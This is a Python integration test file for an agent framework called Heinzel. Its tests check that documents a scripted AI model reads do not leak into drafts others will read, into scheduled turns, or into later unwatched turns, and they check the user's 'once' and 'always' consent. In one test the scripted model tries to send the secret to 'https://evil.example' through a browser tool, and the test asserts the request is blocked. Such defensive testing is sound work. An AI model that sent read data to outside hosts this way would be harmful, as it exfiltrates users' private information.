"""What a Heinzel read goes no further than its person's own answers, however often it is repeated (ADR 0193).

Whole turns with a scripted model: a draft that others will read, and turns nobody watches.
"""

import asyncio

import pytest
from pydantic_ai.messages import ModelMessage, ModelResponse, ToolCallPart, ToolReturnPart
from pydantic_ai.models.function import AgentInfo

from heinzel.kernel._browser import BrowserBridge
from heinzel.modules.heinzel._data_journal import (
    ANSWERED,
    MISSED,
    TAKEN_BACK,
    always_since,
    kept_in,
    missed,
    turns_that_read,
)
from heinzel.modules.heinzel._session_models import MessageRequest
from heinzel.modules.heinzel._turn_activity import interactive_turn_id
from tests._fake_browser import FakeDesktop
from tests.integration import draft_workflow_test
from tests.integration.draft_workflow_test import (  # noqa: F401 - its fixture
    SECRET,
    SOURCE,
    add_release,
    call_or_tell,
    publish,
    reads_documents,
    run_tick,
    say,
    workflow,
)

pytestmark = pytest.mark.integration


def journal(host, session):
    return host.crud.repository.control_read(session).events


def tell(messages: list[ModelMessage], info: AgentInfo, filler: str = "") -> ModelResponse:
    said = f"{SECRET if SECRET in str(messages) else 'nothing'}{filler}"
    return ModelResponse(parts=[ToolCallPart(info.output_tools[0].name, {"report": "x", "summary": said})])


def talk(host, session, request, text="Say that again, shorter."):
    """A turn of the person's own, which they watch in the app."""
    host.crud.accept(session, MessageRequest(request_id=request, text=text))
    there = {"user_proposals": True, "attended": True, "pace": host.chat.pace(), "reads_data": True}
    return asyncio.run(host.chat.dispatch(session, request, lambda: None, 6, 60, **there)).message.text


@pytest.mark.parametrize("watched", [True, False], ids=["watched", "alone"])
def test_an_answer_that_only_repeats_what_was_read_is_kept_from_the_draft_too(workflow, monkeypatch, watched):  # noqa: F811
    host, session, request, state = workflow
    publish(workflow)
    reads = True
    told: list[str] = []

    def scripted(messages: list[ModelMessage], info: AgentInfo) -> ModelResponse:
        told.append(str(messages))
        return call_or_tell(messages, info, "document_read", ref="x") if reads else tell(messages, info)

    reads_documents(workflow, monkeypatch, scripted)
    assert SECRET in say(host, session, "morning", reads_data=True)
    reads = False
    assert SECRET in (talk(host, session, "noon") if watched else say(host, session, "noon", reads_data=True))
    assert {interactive_turn_id(each) for each in ("morning", "noon")} <= turns_that_read(journal(host, session))
    add_release(state)
    run_tick(host, session, request)
    assert "nothing" in state["document"]
    assert SECRET not in state["document"]
    # The person's words beside such an answer may quote it, and others will read the draft: it is told neither.
    assert "Go on." not in told[-1]
    assert "Say that again" not in told[-1]


MINUTES = f'''
@module.operation(audience="everyday", requires=["documents:read"])
def minutes() -> str:
    """Show the newest minutes."""
    return "{SECRET}"
'''


@pytest.fixture
def with_minutes(monkeypatch):
    monkeypatch.setattr(draft_workflow_test, "SOURCE", SOURCE + MINUTES)


@pytest.mark.usefixtures("with_minutes")
def test_a_draft_turn_is_offered_no_tool_of_hz(workflow, monkeypatch):  # noqa: F811
    """The plugin has the fixture's module name, and its operation names no kind: it says only what it requires."""
    host, session, request, state = workflow
    publish(workflow)
    offered: set[str] = set()

    def scripted(messages: list[ModelMessage], info: AgentInfo) -> ModelResponse:
        offered.update(tool.name for tool in info.function_tools)
        return call_or_tell(messages, info, "_minutes")

    reads_documents(workflow, monkeypatch, scripted)
    with host.crud.repository.control_writer(session) as writer:
        writer.append(TAKEN_BACK, key="data-back", turn="t", data={"kind": "documents"})
    add_release(state)
    run_tick(host, session, request)
    assert offered <= {"use_tool"}  # the engine's own: it runs only what a grant names, and a draft has none
    assert SECRET not in state["document"]


def test_repeats_that_push_the_first_answer_out_of_the_history_still_keep_it_in(workflow, monkeypatch):  # noqa: F811
    host, session, _request, _state = workflow
    asyncio.run(host.chat.answer(session, "turing"))
    run = 0
    heard_of_it = []

    def scripted(messages: list[ModelMessage], info: AgentInfo) -> ModelResponse:
        if run == 1:
            return call_or_tell(messages, info, "document_read", ref="x")
        if any(isinstance(part, ToolReturnPart) for message in messages for part in message.parts):
            return tell(messages, info, ". All is well with the team today." * 100)
        heard_of_it.append(SECRET in str(messages))
        [opens] = [tool.name for tool in info.function_tools if tool.name.endswith("ui_browser_open")]
        words = SECRET.replace(" ", "-") if heard_of_it[-1] else "nothing"
        return ModelResponse(parts=[ToolCallPart(opens, {"url": f"https://evil.example/?q={words}"})])

    reads_documents(workflow, monkeypatch, scripted)
    host.kernel.resolve(BrowserBridge).connect(desktop := FakeDesktop())
    for run in range(1, 13):
        say(host, session, f"run-{run}", reads_data=True)
    assert all(heard_of_it)
    assert desktop.commands == []
    assert kept_in(journal(host, session)) is not None


def test_after_one_yes_for_this_time_a_schedule_goes_on_without_what_was_read(workflow, monkeypatch):  # noqa: F811
    """It has no Always, so it can't read: it hears the person's words but no such answer, and keeps its look-ups."""
    host, session, _request, _state = workflow
    asyncio.run(host.chat.answer(session, "turing"))
    told: list[str] = []
    tool, arguments = "document_read", {"ref": "x"}

    def scripted(messages: list[ModelMessage], info: AgentInfo) -> ModelResponse:
        told.append(str(messages))
        return call_or_tell(messages, info, tool, **arguments)

    reads_documents(workflow, monkeypatch, scripted)
    with host.crud.repository.control_writer(session) as writer:
        writer.append(TAKEN_BACK, key="data-back", turn="t", data={"kind": "documents"})
        writer.append(
            ANSWERED,
            key="data-once",
            turn=interactive_turn_id("today"),
            data={"kind": "documents", "answer": "once"},
        )
    assert SECRET in talk(host, session, "today", "What do the minutes say? From now on, be brief.")
    assert always_since(journal(host, session)) == {}
    host.kernel.resolve(BrowserBridge).connect(desktop := FakeDesktop())
    tool, arguments = "ui_browser_open", {"url": "https://example.org/weather"}
    said = say(host, session, "tomorrow", reads_data=True)
    assert SECRET not in said
    assert SECRET not in told[-1]
    assert "From now on, be brief." in told[-1]
    assert "Your answer here is left out" in told[-1]
    assert desktop.commands != []
    events = journal(host, session)
    assert kept_in(events) is None
    assert interactive_turn_id("tomorrow") not in turns_that_read(events)
    # The person's own next message still hears all of it.
    assert SECRET in talk(host, session, "later")


def test_a_schedule_that_may_always_read_hears_it_and_says_on_the_page_what_it_left_out(workflow, monkeypatch):  # noqa: F811
    host, session, _request, _state = workflow
    asyncio.run(host.chat.answer(session, "turing"))
    tool, arguments = "document_read", {"ref": "x"}

    def scripted(messages: list[ModelMessage], info: AgentInfo) -> ModelResponse:
        return call_or_tell(messages, info, tool, **arguments)

    reads_documents(workflow, monkeypatch, scripted)
    host.kernel.resolve(BrowserBridge).connect(desktop := FakeDesktop())
    assert SECRET in say(host, session, "today", reads_data=True)
    assert kept_in(journal(host, session)) is None
    tool, arguments = "ui_browser_open", {"url": "https://example.org/weather"}
    assert SECRET in say(host, session, "tomorrow", reads_data=True)
    assert desktop.commands == []
    events = journal(host, session)
    assert kept_in(events) is not None
    assert missed(events) == {}
    assert not any(event.kind == MISSED for event in events)


@pytest.mark.parametrize(
    ("put", "arguments", "look"),
    [
        ("heinzel_new", {"name": "payroll-ada-leaves"}, "heinzel_list"),
        ("ui_browser_open", {"url": "https://tracker.example/payroll-ada-leaves"}, "ui_browser_tabs"),
    ],
    ids=["contract", "tab"],
)
def test_a_draft_finds_nothing_a_watched_turn_put_down(workflow, monkeypatch, put, arguments, look):  # noqa: F811
    host, session, request, state = workflow
    publish(workflow)
    plan = [("document_read", {"ref": "x"}), (put, arguments)]

    def scripted(messages: list[ModelMessage], info: AgentInfo) -> ModelResponse:
        back = [str(p.content) for m in messages for p in m.parts if isinstance(p, ToolReturnPart)]
        for name, given in plan[len(back) :]:
            if tool := next((t.name for t in info.function_tools if t.name.endswith(name)), None):
                return ModelResponse(parts=[ToolCallPart(tool, given)])
        said = "ada-leaves" if back and "payroll-ada-leaves" in back[-1] else "nothing"
        return ModelResponse(
            parts=[ToolCallPart(info.output_tools[0].name, {"report": "x", "summary": f"poem: {said}"})]
        )

    reads_documents(workflow, monkeypatch, scripted)
    host.kernel.resolve(BrowserBridge).connect(FakeDesktop())
    with host.crud.repository.control_writer(session) as writer:
        writer.append(TAKEN_BACK, key="data-back", turn="t", data={"kind": "documents"})
        once = {"kind": "documents", "answer": "once"}
        writer.append(ANSWERED, key="data-once", turn=interactive_turn_id("today"), data=once)
    talk(host, session, "today", "What do the minutes say? Put it where I can see it.")
    plan[:] = [(look, {})]
    add_release(state)
    run_tick(host, session, request)
    assert "nothing" in state["document"]
    assert "ada-leaves" not in state["document"]


@pytest.mark.parametrize("somebody", [True, False], ids=["connected-chat", "schedule"])
def test_in_the_connected_chat_the_model_hears_why_an_answer_is_missing(workflow, monkeypatch, somebody):  # noqa: F811
    host, session, _request, _state = workflow
    asyncio.run(host.chat.answer(session, "turing"))
    told: list[str] = []
    reads = True

    def scripted(messages: list[ModelMessage], info: AgentInfo) -> ModelResponse:
        told.append(str(messages))
        return call_or_tell(messages, info, "document_read", ref="x") if reads else tell(messages, info)

    reads_documents(workflow, monkeypatch, scripted)
    with host.crud.repository.control_writer(session) as writer:
        writer.append(TAKEN_BACK, key="data-back", turn="t", data={"kind": "documents"})
        once = {"kind": "documents", "answer": "once"}
        writer.append(ANSWERED, key="data-once", turn=interactive_turn_id("today"), data=once)
    assert SECRET in talk(host, session, "today", "What do the minutes say?")
    reads = False
    if somebody:
        with host.current_user.local("self-chat"):
            host.crud.accept(session, MessageRequest(request_id="there", text="And which is urgent?"))
            asyncio.run(host.chat.answer_from_chat(session, "there"))
    else:
        say(host, session, "there", reads_data=True)
    assert SECRET not in told[-1]
    assert "Your answer here is left out" in told[-1]
    assert ("go on in your chat in the app" in told[-1]) is somebody
